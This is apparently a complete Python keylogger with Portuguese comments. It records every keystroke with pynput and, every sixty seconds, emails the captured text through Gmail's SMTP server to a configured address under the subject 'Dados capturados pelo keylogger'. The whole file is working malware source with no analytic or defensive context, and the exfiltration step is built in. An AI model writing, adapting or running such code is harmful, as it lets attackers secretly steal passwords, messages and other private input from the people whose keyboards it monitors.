from email.mime.multipart import MIMEMultipart

from pynput import keyboard
from pynput.keyboard import Key
import smtplib
from email.mime.text import MIMEText
from threading import Timer
log = ""
#configurações de email
email_origem = ""
email_destino = ""
senha_email =""

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = "Dados capturados pelo keylogger"
        msg['From'] = email_origem
        msg['To'] = email_destino
        try:
            server = smtplib.SMTP('smtp.gmail.com',587)
            server.starttls()
            server.login(email_origem,senha_email)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("erro ao enviar email",e)

        log = ""

    Timer(60,enviar_email).start()

def on_press(key):
    global log
    try:
        log+= key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += "[<]"
        else:
            pass
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()
